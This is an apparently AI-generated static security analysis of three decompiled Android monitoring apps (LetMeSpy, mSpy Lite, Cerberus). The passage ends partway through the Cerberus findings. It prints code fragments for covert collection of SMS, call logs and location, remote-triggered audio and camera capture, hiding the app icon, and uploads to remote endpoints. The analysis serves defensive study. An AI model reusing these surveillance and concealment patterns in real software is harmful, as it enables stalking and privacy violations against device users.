# Static Analysis using LLMs

ChatGPT was used as the Large Language Model (LLM) for the AI-assisted static analysis. The same model (GPT-6) and only one prompt was used to analyze all three Android applications.

The analysis was performed on decompiled Java source code obtained using JADX-GUI v.1.5.1. The applications were not executed.

The prompt used is in the file `prompt-decompiled.txt`.

The answer obtained is the following:

## Android application static security analysis

The uploaded archive is accessible. I have started with archive-level inspection, without executing, installing, or otherwise running any of the APKs.

The initial inspection confirms that the archive contains three separate Android applications, each with its own JADX-style decompilation directory.

### 1. Archive overview — initial inventory

* **4,868** — Archive entries, including directories
* **3** — Android applications
* **2,646** — Java source files
* **734** — XML files

**Archive integrity check:** Passed

ZIP integrity test found no corrupted archive entries. This does not yet establish that every file is semantically complete or readable.

#### Application inventory

| Application | Files | Java files | XML files | APK |
| :--- | :--- | :--- | :--- | :--- |
| `sample_01` | 948 | 750 | 90 | Present |
| `sample_02` | 3,099 | 1,852 | 537 | Present |
| `sample_03` | 169 | 44 | 107 | Present |
| **Total** | **4,216** | **2,646** | **734** | **3** |

*The file counts above exclude directory entries.*

#### Other identified file types

* 792 PNG images.
* 3 DEX files.
* 20 KML files.
* 2 CSS files.
* 2 JavaScript files.
* 1 HTML file.
* 1 properties file.
* 1 shell script.
* 1 text file.
* APK files and associated signing metadata.

No standalone Kotlin source files or Smali files have been identified by their file extensions in the initial inventory.

The three manifests are present:

* `sample_01/resources/AndroidManifest.xml`
* `sample_02/resources/AndroidManifest.xml`
* `sample_03/resources/AndroidManifest.xml`

The archive therefore contains substantial material for static analysis. However, the presence of decompiled Java and resource files does not guarantee that all original application logic can be reconstructed.

**Important:** These are preliminary inventory results, not security findings. I will distinguish the files actually inspected from those merely catalogued.

### 2. Analysis methodology and initial structural observations

The analysis uses the decompiled files as the primary evidence source. The three APKs are treated as separate applications, and third-party libraries are distinguished from application-specific code wherever possible.

The inspection process includes:

1. Enumerating all archive entries and checking ZIP integrity.
2. Reading the three manifests and extracting permissions and components.
3. Indexing Java and XML contents for sensitive API references.
4. Following relevant implementations into storage, background execution, and network communication classes.
5. Checking whether apparent source-to-sink relationships are supported by actual method calls.
6. Recording decompilation defects and files requiring manual validation.

#### Application identities

| Sample | Package name | Version | Declared target SDK |
| :--- | :--- | :--- | :--- |
| 1 | `pl.lidwin.letmespy` | 1.05 | 20 |
| 2 | `com.mspy.lite` | 1.4.2 | 25 |
| 3 | `com.lsdroid.cerberus` | 2.3 | 14 |

*These identities are extracted directly from the manifests.*

#### Preliminary structural risk indicators

The manifest and initial source inspection reveal three substantially different implementations.

* **Sample 1 — LetMeSpy:** Contains explicit SMS and call-log monitoring, location collection, a persistent service, local SQLite storage, and a network sender.
* **Sample 2 — mSpy Lite:** Contains a sensor-based monitoring architecture, contact and call-log collection, application inventory functionality, scheduled synchronization, and a dedicated data-sending service.
* **Sample 3 — Cerberus:** Contains device administration, reboot persistence, location tracking, remote command handling, SMS and call-log access, audio recording, and camera-related functionality.

These are observations about implemented capabilities. They are not yet a conclusion about authorization, user consent, or the circumstances in which each feature operates.

### 3. Application 1 — LetMeSpy (pl.lidwin.letmespy)

**Strong evidence of sensitive-data collection and transmission**

#### 3.1 Manifest analysis

The manifest declares 16 permissions.

| Permission | Security significance |
| :--- | :--- |
| `INTERNET` | Allows network communication |
| `READ_SMS` | Allows reading stored SMS messages |
| `RECEIVE_SMS` | Allows receiving SMS broadcasts |
| `RECEIVE_BOOT_COMPLETED` | Supports automatic startup after reboot |
| `PROCESS_OUTGOING_CALLS` | Allows interception of outgoing-call events on supported Android versions |
| `READ_CALL_LOG` | Allows access to call history |
| `READ_CONTACTS` | Allows reading contact information |
| `ACCESS_FINE_LOCATION` | Allows precise location access |
| `ACCESS_COARSE_LOCATION` | Allows approximate location access |
| `RECORD_AUDIO` | Allows microphone recording |
| `WRITE_EXTERNAL_STORAGE` | Allows writing external storage |
| `READ_EXTERNAL_STORAGE` | Allows reading external storage |
| `GET_ACCOUNTS` | Allows access to certain account information on applicable Android versions |
| `WAKE_LOCK` | Allows keeping the processor awake |
| Google C2DM receive | Supports push messaging |
| Application-specific C2DM permission | Supports protected application push messaging |

The microphone permission is particularly noteworthy because the inspected implementation also contains a `MediaRecorder` reference in `library/Action.java`. Its actual invocation and relationship to a remote command require further inspection.

#### 3.2 Components and persistence

| Component | Type | Observation |
| :--- | :--- | :--- |
| `LMSService` | Service | Central monitoring and synchronization service |
| `StartReceiver` | Receiver | Starts `LMSService` following boot |
| `SmsIn` | Receiver | Receives SMS broadcasts |
| `CallOutIn` | ContentObserver | Monitors call-log changes |
| `PushReceiver` | Receiver | Handles push notifications |
| `LunchActivity` | Activity | Main launcher activity |
| Other activities | Activities | Login, registration, authorization and dashboard functionality |

Two important manifest observations:

* `StartReceiver` is explicitly non-exported and listens for `BOOT_COMPLETED`.
* `SmsIn` is explicitly exported and requires the `BROADCAST_SMS` permission.

Several other components do not specify `android:exported`. Because this application targets SDK 20, their effective export behavior must be interpreted using the historical Android platform defaults, rather than assuming that omission means non-exported.

#### 3.3 Findings

##### LS-01 — SMS collection and local storage

**High** | *High confidence*

* **File:** `sources/pl/lidwin/letmespy/SmsIn.java`
* **Class:** `SmsIn`
* **Method:** `onReceive()`

Evidence:

```java
if (this.uf.isCollectPhone()
    && intent.getAction().equals(
        "android.provider.Telephony.SMS_RECEIVED")) {

    Object[] smsExtra = (Object[]) extras.get("pdus");

    for (Object obj : smsExtra) {
        SmsMessage sms = SmsMessage.createFromPdu((byte[]) obj);
        String body = sms.getMessageBody().toString();
        String number = sms.getOriginatingAddress();
        String timestamp = Long.toString(sms.getTimestampMillis());

        db.addMsg(number, body, timestamp, "0");
    }
}
```

**Confirmed behavior:** When the collection setting is enabled and an SMS-received broadcast is processed, the implementation extracts the message body, originating number and timestamp and writes them to the local database.

The database implementation is in:
`library/WriterSQL.java`, method `addMsg()`.

It creates a SQLite table containing:

* Message ID.
* Phone number.
* Message body.
* Timestamp.
* Message type.

**Security relevance:** This provides a concrete mechanism for collecting private message contents, rather than merely declaring SMS permissions.

##### LS-02 — Call-log monitoring and storage

**High** | *High confidence*

* **File:** `sources/pl/lidwin/letmespy/CallOutIn.java`
* **Class:** `CallOutIn`
* **Methods:** `logCallLog()` and `onChange()`

Evidence:

```java
Uri.parse("content://call_log/calls")
```

The implementation queries:

```java
String[] columns = {
    "_id", "number", "date",
    "duration", "name", "type"
};
```

It then writes the retrieved information using:

```java
db.addCall(number, name, timestamp, duration, type);
```

The observer is registered inside `LMSService.onCreate()`:

```java
contentResolver.registerContentObserver(
    mediaUri, false, custObser
);
```

**Confirmed behavior:** The application registers an observer for changes to the call-log provider and stores newly detected call information locally.

The code's handling of only the latest record and its exception handling should be examined manually, but these implementation details do not change the confirmed collection capability.

##### LS-03 — Location collection

**High** | *High confidence*

* **File:** `sources/pl/lidwin/letmespy/library/Locator.java`
* **Class:** `Locator`
* **Methods:** `getLocation()`, `onLocationChanged()`, `WriteLocation()`

Evidence:

```java
this.locationManager.requestLocationUpdates(
    this.bestProvider,
    1200000L,
    50.0f,
    this
);
```

When a location update arrives:

```java
this.latitude = String.valueOf(location.getLatitude());
this.longitude = String.valueOf(location.getLongitude());

WriteLocation(this.latitude, this.longitude);
```

The resulting coordinates are saved using:

```java
this.db.addLoc(lat, lon, timestamp);
```

An alternative implementation exists in `LocatorPlay.java`, using Google Play Services.

It configures:

* Location request interval: 30 minutes.
* Fastest interval: 20 minutes.
* Minimum movement threshold before writing another location: 50 metres.

**Confirmed behavior:** Both implementations contain functional location acquisition and local persistence logic.

The central service chooses between the Google Play Services and older `LocationManager` implementations.

##### LS-04 — Periodic background monitoring and synchronization

**High** | *High confidence*

* **File:** `sources/pl/lidwin/letmespy/LMSService.java`
* **Class:** `LMSService`
* **Methods:** `onCreate()`, `startRepeatingTask()`, `startLocTask()`

The service:

1. Creates a `Sender`.
2. Registers an SMS content observer.
3. Registers a call-log content observer.
4. Initializes location collection.
5. Starts recurring handler tasks.

Relevant configuration from `library/MySettings.java`:

| Parameter | Value |
| :--- | :--- |
| Service synchronization interval | 120,000 ms |
| Location interval | 300,000 ms |
| Maximum ping interval | 1,800,000 ms |

The service's recurring runnable invokes:

```java
int sendcount = LMSService.this.se.sendLogs();
```

This is significant because the background synchronization is connected to the class responsible for transmitting collected records.

The service can also display a notification through `showNotify()`. However, notification display depends on the application's `isNotify()` setting and is not guaranteed for every collection operation.

##### LS-05 — Transmission of collected SMS, call-log and location data

**Critical** | *High confidence*

* **File:** `sources/pl/lidwin/letmespy/library/Sender.java`
* **Class:** `Sender`
* **Methods:** `sendLogs()`, `sendMsg()`, `sendCall()`, `sendLoc()`, `sendLogTask.doInBackground()`

The method `sendLogs()` invokes:

```java
sendMsgPacket();
sendCallPacket();
sendLocPacket();
```

The SMS transmission method includes:

```java
params.add(new BasicNameValuePair("m_n", msg.number));
params.add(new BasicNameValuePair("m_m", msg.message));
params.add(new BasicNameValuePair("m_d", msg.timestamp));
```

The call-log transmission method includes:

```java
params.add(new BasicNameValuePair("m_n", call.number));
params.add(new BasicNameValuePair("m_na", call.name));
params.add(new BasicNameValuePair("m_d", call.timestamp));
params.add(new BasicNameValuePair("m_du", call.duration));
```

The location transmission method includes:

```java
params.add(new BasicNameValuePair("l_lon", loc.lon));
params.add(new BasicNameValuePair("l_lat", loc.lat));
params.add(new BasicNameValuePair("l_d", loc.timestamp));
```

The asynchronous sender ultimately invokes:

```java
Sender.this.io.PostString(
    MySettings.engineURL,
    listArr[0]
);
```

The configured endpoint is:
`https://letmespy.com/api/`

The corresponding implementation is `library/MyIO.java`, method `PostString()`, which executes an HTTP POST request.

**Confirmed behavior:** The implementation establishes source-to-storage-to-network flows for SMS messages, call records and location coordinates.

Successful server-side receipt cannot be established from static code alone.

The sender also deletes individual database records after a successful response, as determined by its response-parsing logic.

##### LS-06 — File upload functionality

**Medium** | *High confidence*

* **File:** `sources/pl/lidwin/letmespy/library/MyIO.java`
* **Class:** `MyIO`
* **Method:** `PostFile()`

The implementation opens a local file:

```java
new FileInputStream(new File(filename));
```

It configures an HTTP POST request with:

```java
connection.setRequestMethod("POST");
connection.setRequestProperty(
    "Content-Type",
    "multipart/form-data;boundary=*****"
);
```

It then writes file contents to the request output stream.

The `Sender.sendFile()` method constructs an endpoint under `letmespy.com/api/index.php`.

**Confirmed behavior:** A file-upload mechanism is implemented.

**Inconclusive:** The inspected evidence does not yet establish which collected files are selected for upload or whether this capability is routinely invoked.

#### 3.4 Application 1 — preliminary assessment

The strongest evidence is not the permission list. It is the connected implementation:

**SMS / call logs / location**

1. Collection through broadcast receivers, content observers and location APIs
2. Local persistence through `WriterSQL`
3. Periodic retrieval through `Sender.sendLogs()`
4. HTTP POST transmission through `MyIO.PostString()`

*Three supported source-to-network flows*

This application presents strong static evidence of remote monitoring functionality. Its actual use, authorization model and deployment context remain outside what can be established from these files.

### 4. Application 2 — mSpy Lite (com.mspy.lite)

**Strong evidence of systematic monitoring and remote synchronization**

This application has a more structured architecture than Sample 1. Its implementation separates monitoring into sensors, database access objects (DAOs), a background service and an API communication layer.

#### 4.1 Manifest analysis

The manifest declares 16 permissions.

| Permission | Security significance |
| :--- | :--- |
| `INTERNET` | Network communication |
| `ACCESS_NETWORK_STATE` | Network connectivity information |
| `READ_SMS` | Reading SMS data |
| `READ_PHONE_STATE` | Access to telephony and device identifiers |
| `READ_CALL_LOG` | Reading call history |
| `ACCESS_FINE_LOCATION` | Precise location |
| `READ_CONTACTS` | Reading contact information |
| `WAKE_LOCK` | Keeping the processor awake |
| `RECEIVE_BOOT_COMPLETED` | Restarting functionality following reboot |
| `VIBRATE` | Vibration control |
| `CAMERA` | Camera access, subject to runtime implementation |
| Google Play billing | Subscription and payment functionality |
| Launcher shortcut permissions | Creating or removing launcher shortcuts |
| Google C2DM receive | Push messaging |
| Application-specific C2DM permission | Protected messaging |

The camera permission should not automatically be interpreted as covert photography. The application includes a barcode-capture activity, providing a plausible legitimate explanation for camera functionality.

#### 4.2 Components and background execution

The important components include:

| Component | Type | Function indicated by implementation |
| :--- | :--- | :--- |
| `ChildForegroundService` | Service | Initializes and manages monitoring sensors |
| `DataSenderService` | Service | Collects stored sensor records and transmits them |
| `DataFlowController` | Service | Handles parent-side data-flow control |
| `NetworkAvailabilityService` | Service | Google Play task execution |
| `InstalledAppsSensor` | Receiver | Tracks installed and removed applications |
| `ChildFlowController` | Receiver | Handles boot and monitoring lifecycle events |
| `NotificationsController` | Receiver | Handles notifications and geofencing events |
| `FirebaseMessagingService` | Service | Receives push messages |
| `GeoFenceSyncService` | Service | Geofence synchronization |
| `LocationAddressesLoader` | Service | Location address processing |

The `ChildFlowController.onReceive()` method explicitly handles:

```java
case "android.intent.action.BOOT_COMPLETED":
    ChildForegroundService.a(false);
    break;
```

The application also starts its monitoring service after pairing confirmation and certain push notifications.

#### 4.3 Findings

##### MS-01 — Contact collection

**High** | *High confidence*

* **File:** `sources/com/mspy/lite/child/sensor/b.java`
* **Class:** `com.mspy.lite.child.sensor.b`
* **Methods:** `e()`, `f()`, and associated contact-query methods.

The implementation queries:
`ContactsContract.Contacts.CONTENT_URI`

It additionally queries:

* `ContactsContract.CommonDataKinds.Phone.CONTENT_URI`
* `ContactsContract.CommonDataKinds.Email.CONTENT_URI`
* `ContactsContract.Data.CONTENT_URI`

The retrieved information includes:

* Contact identifiers.
* Telephone numbers.
* Email addresses.
* Organization information.
* Postal addresses.
* Contact-event information.

The implementation checks `READ_CONTACTS` before collecting the records.

The collected contact models are persisted using `ContactItemDao`.

**Confirmed behavior:** Contact information is queried and stored in the application's database.

##### MS-02 — Call-log collection

**High** | *High confidence*

* **File:** `sources/com/mspy/lite/child/sensor/n.java`
* **Class:** `com.mspy.lite.child.sensor.n`
* **Methods:** `a()`, `a(Cursor)`, `c()`, `onChange()`

Evidence:

```java
CallLog.Calls.CONTENT_URI
```

The implementation requests:

```java
new String[]{
    "number",
    "type",
    "duration",
    "date"
};
```

It also registers a content observer:

```java
registerContentObserver(
    CallLog.Calls.CONTENT_URI,
    true,
    this
);
```

The retrieved information is converted into call models and persisted through `CallItemDao`.

The implementation maintains a timestamp to avoid repeatedly collecting previously processed records.

**Confirmed behavior:** The application collects call-log records and monitors subsequent changes.

##### MS-03 — SMS and MMS collection

**High** | *High confidence*

* **Files:**
  * `sources/com/mspy/lite/child/sensor/u.java`
  * `sources/com/mspy/lite/child/sensor/r.java`
  * `sources/com/mspy/lite/child/sensor/i.java`
* **Classes:** `u`, `r`, `i`
* **Relevant methods:** `f()`, `g()`, `h()`, `onChange()`, and `r.a(Cursor)`.

The abstract sensor class `u` accesses message-provider data through `ContentResolver`.

Its permission check is:

```java
if (android.support.v4.b.a.a(
    this.f2758b,
    "android.permission.READ_SMS"
) != 0) {
    // Permission forbidden
}
```

The SMS implementation in `r.java` retrieves:

* `"body"`
* `"address"`
* `"type"`
* `"date"`

The values are converted into message models, including message direction and state.

The implementation stores the resulting records through `SmsItemDao`.

The class `i.java` also contains MMS-related code, including queries against:
`content://mms/{0}/addr`

However, important portions of `i.java` contain JADX-generated incomplete method bodies. Its complete MMS processing logic therefore requires manual inspection.

**Confirmed:** SMS collection and local persistence.

**Potential:** Complete MMS collection and processing. The available decompilation is insufficient to reconstruct every operation.

##### MS-04 — Periodic location tracking

**High** | *High confidence*

* **Files:**
  * `sources/com/mspy/lite/child/sensor/a.java`
  * `sources/com/mspy/lite/child/sensor/f.java`
* **Classes:** `a`, `f`
* **Methods:** `a_(Bundle)`, `d()`, `a(Location)`

The application uses Google Play Services location functionality.

The location request is configured in `f.java`:

```java
new LocationRequest()
    .c(TimeUnit.MINUTES.toMillis(5L))
    .a(TimeUnit.MINUTES.toMillis(20L))
    .b(TimeUnit.MINUTES.toMillis(30L))
    .a(100)
    .a(30.0f);
```

The received location is converted into a model containing:

* Timestamp.
* Latitude.
* Longitude.
* Accuracy.

It is then stored through:

```java
this.c.b().c((LocationItemDao) b2);
```

**Confirmed behavior:** Location updates are requested and saved locally when the sensor is initialized and location permission is available.

The five-, twenty- and thirty-minute values are configuration parameters in the decompiled location-request builder. Their precise mapping to provider-specific timing fields should be checked against the corresponding Google Play Services API version.

##### MS-05 — Device identifiers and installed-application inventory

**Medium** | *High confidence*

* **File:** `sources/com/mspy/lite/child/sensor/q.java`
* **Class:** `q`
* **Method:** `a()`

The implementation accesses `TelephonyManager` and collects, subject to permission checks:

```java
telephonyManager.getLine1Number();
telephonyManager.getSimSerialNumber();
telephonyManager.getSubscriberId();
telephonyManager.getDeviceId();
```

It also retrieves:

* Android version.
* Application version.
* Device serial.
* Network operator.
* Battery level.
* Storage information.
* Camera hardware availability.

The installed-app sensor is:

* **File:** `sources/com/mspy/lite/child/sensor/InstalledAppsSensor.java`
* **Class:** `InstalledAppsSensor`
* **Methods:** `b(Context)`, `onReceive()`

Evidence:

```java
packageManager.getInstalledPackages(0);
```

The implementation records application labels, package names, versions and whether an application is a system application.

It also handles package-added and package-removed broadcasts.

**Confirmed behavior:** The application inventories installed applications and gathers certain device and telephony identifiers.

##### MS-06 — Monitoring lifecycle and visible foreground service

**High** | *High confidence*

* **File:** `sources/com/mspy/lite/child/service/ChildForegroundService.java`
* **Class:** `ChildForegroundService`
* **Methods:** `onStartCommand()`, `d(boolean)`, `a(ServiceMode)`, `e(boolean)`

The service initializes several sensor classes, including:

* Call monitoring.
* Location monitoring.
* Contact monitoring.
* SMS monitoring.
* Additional device/application sensors.

Its normal startup method calls:

```java
startForeground(
    707,
    new o.b(this)
        .b(getText(R.string.child_monitoring_info))
        .a((CharSequence) getString(R.string.app_name))
        .a()
);
```

This confirms that the application implements a foreground service with a notification.

It also has a `PANIC` service mode and methods for stopping and deinitializing sensors.

**Important distinction:** The existence of a panic mode does not prove that the notification is suppressed. In fact, the normal startup path explicitly displays a notification. Whether the panic mode changes visibility needs further examination of `PanicModeService` and related resources.

##### MS-07 — Scheduled synchronization and remote transmission

**Critical** | *High confidence*

* **Files:**
  * `sources/com/mspy/lite/child/service/DataSenderService.java`
  * `sources/com/mspy/lite/child/c/d.java`
  * `sources/com/mspy/lite/child/a/a.java`
  * `sources/com/mspy/lite/child/a/b/b.java`
  * `sources/com/mspy/lite/child/b/b.java`

The `DataSenderService` constructor initializes a collection of sensor data sources:

```java
this.f2764b.add(new d<>(b2.c(), SensorType.APPS, 100));
this.f2764b.add(new d<>(b2.f(), SensorType.CALLS, 100));
this.f2764b.add(new d<>(b2.e(), SensorType.SMS, 220));
```

It also initializes additional sensor sources, including contacts and location.

The periodic synchronization method schedules:

```java
TimeUnit.MINUTES.toSeconds(20L)
```

The service collects records, groups them by `SensorType`, and constructs a transmission package.

The API interface `child/a/a.java` declares:

```java
@POST("child/send")
Call<com.mspy.lite.common.api.response.c> a(
    @Body com.mspy.lite.child.a.b.b bVar
);
```

The Retrofit builder in `child/b/b.java` configures the API client using:

```java
.baseUrl(aVar.I())
```

The default configured base URL in `common/c/a.java` is:
`https://pipe.thd.cc/play/`

Consequently, the default data submission route is:
`https://pipe.thd.cc/play/child/send`

There is also a user-configurable base URL setting. Therefore, the default endpoint is not necessarily the endpoint used in every installation.

**Confirmed behavior:** The implementation collects stored sensor data, packages it and invokes the remote `child/send` API.

The exact endpoint used at runtime cannot be determined from the static source alone because the base URL is configurable.

#### 4.4 Application 2 — preliminary assessment

The architecture provides evidence of a deliberately integrated monitoring and synchronization system.

**Monitoring architecture**

1. Dedicated sensors access contacts, SMS, calls, location and application inventory
2. Data is persisted using database access objects
3. `DataSenderService` retrieves and packages sensor records
4. Retrofit submits packages to the `child/send` API

*Strongly supported collection-to-transmission architecture*

The foreground notification and parent/child pairing architecture are important contextual evidence. This application appears designed for remote parental monitoring, but the presence of a pairing mechanism does not independently establish informed consent by the monitored device user.

### 5. Application 3 — Cerberus (com.lsdroid.cerberus)

**Very strong evidence of remote surveillance and device-control capabilities**

Cerberus has the broadest set of sensitive capabilities among the three applications examined so far. Its architecture includes remote command processing, device administration, location tracking, audio recording, camera capture, message collection and device-control functions.

#### 5.1 Manifest analysis

The manifest declares 30 permission entries, including an application-specific permission.

| Permission | Security significance |
| :--- | :--- |
| `ACCESS_FINE_LOCATION` | Precise location |
| `ACCESS_COARSE_LOCATION` | Approximate location |
| `WRITE_SETTINGS` | Modify system settings |
| `WRITE_SECURE_SETTINGS` | Modify protected system settings where authorized |
| `RECORD_AUDIO` | Microphone recording |
| `READ_PHONE_STATE` | Telephony and device identifiers |
| `MODIFY_PHONE_STATE` | Restricted telephony control |
| `READ_CONTACTS` | Contact access |
| `ACCESS_WIFI_STATE` | Wi-Fi information |
| `CHANGE_WIFI_STATE` | Wi-Fi configuration |
| `INTERNET` | Network communication |
| `SEND_SMS` | Sending SMS |
| `RECEIVE_SMS` | Receiving SMS |
| `WAKE_LOCK` | Keeping the processor awake |
| `RECEIVE_BOOT_COMPLETED` | Boot persistence |
| `WRITE_EXTERNAL_STORAGE` | External file writing |
| `READ_SMS` | Reading stored messages |
| `READ_CALL_LOG` | Reading call history |
| `CALL_PHONE` | Initiating telephone calls |
| `PROCESS_OUTGOING_CALLS` | Intercepting outgoing-call events |
| `MODIFY_AUDIO_SETTINGS` | Audio configuration |
| `SYSTEM_ALERT_WINDOW` | Displaying windows over other applications |
| Google C2DM receive | Push communication |
| Billing permission | Subscription functionality |
| JuiceDefender permissions | Integration with external device-management functionality |
| Application-specific C2DM permission | Protected push communication |

The application also declares a device administration receiver.

The device administration policy XML is:
`resources/res/xml/device_admin.xml`

It declares:

```xml
<uses-policies>
    <force-lock/>
    <wipe-data/>
    <reset-password/>
    <watch-login/>
</uses-policies>
```

These policies support screen locking, device wiping, password management and failed-login monitoring, subject to device-admin activation and platform restrictions.

#### 5.2 Components

| Component | Type | Purpose |
| :--- | :--- | :--- |
| `CerberusService` | Service | Central remote-command execution |
| `TrackService` | Service | Location tracking |
| `SnapPicService` | Service | Camera capture |
| `VideoService` | Service | Video capture |
| `AdminReceiver` | Receiver | Device administration |
| `BootReceiver` | Receiver | Reboot persistence |
| `SmsReceiver` | Receiver | SMS command processing |
| `C2DMReceiver` | Receiver | Remote push-command processing |
| `TrackReceiver` | Receiver | Location-history recording |
| `ConnectivityReceiver` | Receiver | Network connectivity events |
| `StartReceiver` | Receiver | Outgoing-call-related startup |
| `BillingReceiver` | Receiver | Billing notifications |

Unlike Sample 2, the inspected Cerberus service implementation does not call `startForeground()`. Its services use other persistence mechanisms, including boot receivers, alarms, wake locks and remote command activation.

#### 5.3 Findings

##### CB-01 — Automatic startup and persistence after reboot

**High** | *High confidence*

* **File:** `sources/com/lsdroid/cerberus/BootReceiver.java`
* **Class:** `BootReceiver`
* **Method:** `onReceive()`

The receiver:

1. Reads application configuration from shared preferences.
2. Restores configuration if necessary.
3. Checks whether the application is configured to be hidden.
4. Registers for C2DM if necessary.
5. Schedules an alarm.
6. Registers passive location updates when location history is enabled.
7. Starts `CerberusService`.

Evidence:

```java
Intent myStarterIntent =
    new Intent(context, CerberusService.class);

myStarterIntent.putExtra("call", 8);

context.startService(myStarterIntent);
```

It also registers passive location updates:

```java
locationManager.requestLocationUpdates(
    "passive",
    0L,
    0.0f,
    locationListenerPassivePendingIntent
);
```

**Confirmed behavior:** Boot processing can restart the central service and resume configured background functionality.

##### CB-02 — Remote command execution

**Critical** | *High confidence*

* **File:** `sources/com/lsdroid/cerberus/C2DMReceiver.java`
* **Class:** `C2DMReceiver`
* **Method:** `onReceive()`

The receiver interprets remote messages and translates them into commands for `CerberusService`.

The supported command set includes:

* `CALLLOG`
* `SMSLOG`
* `RECORDAUDIO`
* `START_TRACKING`
* `STOP_TRACKING`
* `DEVICEINFO`
* `TAKEPICTURE`
* `CAPTUREVIDEO`
* `SCREENSHOT`
* `HIDE`
* `UNHIDE`
* `WIPE`
* `WIPESD`
* `LOCK`
* `UNLOCK`
* `REBOOT`

For example:

```java
} else if (message.equals("RECORDAUDIO")) {
    this.serviceIntent.putExtra("call", 12);
    this.serviceIntent.putExtra("param", param);
}
```

And:

```java
} else if (message.equals("TAKEPICTURE")) {
    this.serviceIntent.putExtra("call", 22);
    this.serviceIntent.putExtra("param", param4);
}
```

Finally:

```java
context.startService(this.serviceIntent);
```

**Confirmed behavior:** Remote push messages can trigger sensitive operations through the central service.

The remote command channel's complete authentication and server-side authorization model cannot be established from the receiver alone.

##### CB-03 — Location tracking and transmission

**Critical** | *High confidence*

* **Files:**
  * `sources/com/lsdroid/cerberus/TrackService.java`
  * `sources/com/lsdroid/cerberus/TrackReceiver.java`
  * `sources/com/lsdroid/cerberus/CerberusService.java`
  * `sources/com/lsdroid/cerberus/Utils.java`

The `TrackService.onStartCommand()` method requests both GPS and network location updates:

```java
this.lm.requestLocationUpdates(
    "network", 0L, 0.0f, this.networkListener
);
this.lm.requestLocationUpdates(
    "gps", 0L, 0.0f, this.gpsListener
);
```

The service's tracking thread repeatedly transmits:

* Device ID.
* Latitude.
* Longitude.
* Accuracy.
* Timestamp.
* Battery level.

Evidence:

```java
Utils.doHttpPost(
    "https://www.cerberusapp.com/comm/sendlocation.php",
    nvps
);
```

The thread sleeps for 15 seconds between iterations.

The location-history functionality is separate.

`TrackReceiver.onReceive()` stores coordinates in an internal file named `track`, while `CerberusService.sendHistory()` reads that file and submits it to:
`https://www.cerberusapp.com/comm/sendtrack.php`

**Confirmed behavior:** The application implements continuous tracking when the tracking command is activated, as well as a separate passive location-history mechanism when enabled.

Both mechanisms have identifiable transmission or local-storage destinations.

##### CB-04 — SMS and call-log collection and transmission

**Critical** | *High confidence*

* **Files:**
  * `sources/com/lsdroid/cerberus/Utils.java`
  * `sources/com/lsdroid/cerberus/CerberusService.java`

The call-log method is:

```java
Utils.viewCallLog(this);
```

It queries:
`CallLog.Calls.CONTENT_URI`

The retrieved data includes:

* Telephone number.
* Contact name.
* Call date.
* Call type.

The SMS-log method is:

```java
Utils.viewSmsLog(this);
```

It queries:
`Uri.parse("content://sms")`

The retrieved data includes:

* Sender or recipient.
* Message body.
* Date.
* Message direction.
* Associated contact name.

The central service then calls:

```java
Utils.sendMessage(
    CerberusService.this.deviceId,
    message,
    CerberusService.this.batteryLevel
);
```

The corresponding network method sends the information to:
`https://www.cerberusapp.com/comm/sendmessage.php`

**Confirmed behavior:** The application implements source-to-network flows for call-log and SMS-log information.

###### CB-05 — Microphone recording and audio upload

**Critical** | *High confidence*

* **Files:**
  * `sources/com/lsdroid/cerberus/CerberusService.java`
  * `sources/com/lsdroid/cerberus/Utils.java`
* **Methods:** `recordAudio()`, `startAudioRecording()`

The central service accepts the `RECORDAUDIO` command.

It then calls:

```java
Utils.startAudioRecording(
    getApplicationContext(),
    this.deviceId,
    date,
    seconds
);
```

The audio implementation uses:

```java
MediaRecorder recorder = new MediaRecorder();
recorder.setAudioSource(1);
```

It prepares and starts recording:

```java
recorder.prepare();
recorder.start();
```

The recording duration is bounded by the command parameter, with a maximum of 300 seconds.

The resulting file is uploaded through:

```java
Utils.postFile(
    true,
    false,
    "https://www.cerberusapp.com/comm/sendaudiofile.php",
    id,
    filename,
    new File(...),
    "",
    "",
    ""
);
```

**Confirmed behavior:** The code implements remote-triggered audio recording, local file creation and upload to a specified HTTPS endpoint.

This is among the most significant findings in the entire archive.

##### CB-06 — Camera and video capture

**Critical** | *High confidence*

* **Files:**
  * `sources/com/lsdroid/cerberus/CerberusService.java`
  * `sources/com/lsdroid/cerberus/SnapPicService.java`
  * `sources/com/lsdroid/cerberus/VideoService.java`
  * `sources/com/lsdroid/cerberus/Utils.java`

The central service supports:

```java
takePicture(...)
captureVideo(...)
```

The photo operation starts `SnapPicService` or a camera activity.

The video operation starts `VideoService` or a video activity.

The file-upload implementation in `Utils.postFile()` supports three content types:

* `audio/3gp`
* `video/3gp`
* `image/jpeg`

It sends files using HTTP POST and includes the device identifier and filename in request headers.

**Confirmed behavior:** Remote camera and video capture mechanisms are implemented.

The actual camera acquisition behavior and capture visibility should be manually inspected in `SnapPicService` and `VideoService`, particularly because some capture functionality uses activities rather than background services.

##### CB-07 — Application concealment

**High** | *High confidence*

* **File:** `sources/com/lsdroid/cerberus/CerberusService.java`
* **Class:** `CerberusService`
* **Methods:** `hide()`, `unhide()`

Evidence:

```java
getPackageManager().setComponentEnabledSetting(
    new ComponentName(
        getApplicationContext(),
        StartActivity.class
    ),
    2,
    1
);
```

The implementation also stores:

```java
this.editor.putBoolean("hidden", true);
```

The boot receiver checks this preference and disables the launcher activity again when necessary.

**Confirmed behavior:** The application contains an explicit mechanism to disable its launcher activity and restore this configuration after reboot.

This is a strong concealment indicator. It should not be confused with ordinary notification management.

##### CB-08 — Device administration and failed-unlock monitoring

**High** | *High confidence*

* **Files:**
  * `sources/com/lsdroid/cerberus/AdminReceiver.java`
  * `resources/res/xml/device_admin.xml`

The application requests device-administration capabilities, including:

* Force lock.
* Wipe data.
* Reset password.
* Watch login attempts.

The `AdminReceiver.onPasswordFailed()` method checks:

```java
mDPM.getCurrentFailedPasswordAttempts();
```

If the configured threshold is reached, it activates camera-capture functionality and sends a remote notification.

**Confirmed behavior:** The implementation reacts to failed device-unlock attempts and can trigger a photograph-capture operation.

The feature depends on device administration being enabled and its relevant configuration being activated.

##### CB-09 — SMS command processing and broadcast interception

**High** | *High confidence*

* **File:** `sources/com/lsdroid/cerberus/SmsReceiver.java`
* **Class:** `SmsReceiver`
* **Method:** `onReceive()`

Evidence:

```java
abortBroadcast();
```

The receiver processes incoming SMS messages and checks whether they contain the application command prefix:

```java
if (this.wordsUpper[0].equals("CERBERUS"))
```

It verifies a supplied password using MD5 or SHA-1 comparisons against stored configuration, and checks an authorization-related value.

It supports commands such as:

* `FIND`.
* `SIMINFO`.
* `TAKEPICTURE`.
* `STARTEMERGENCY`.
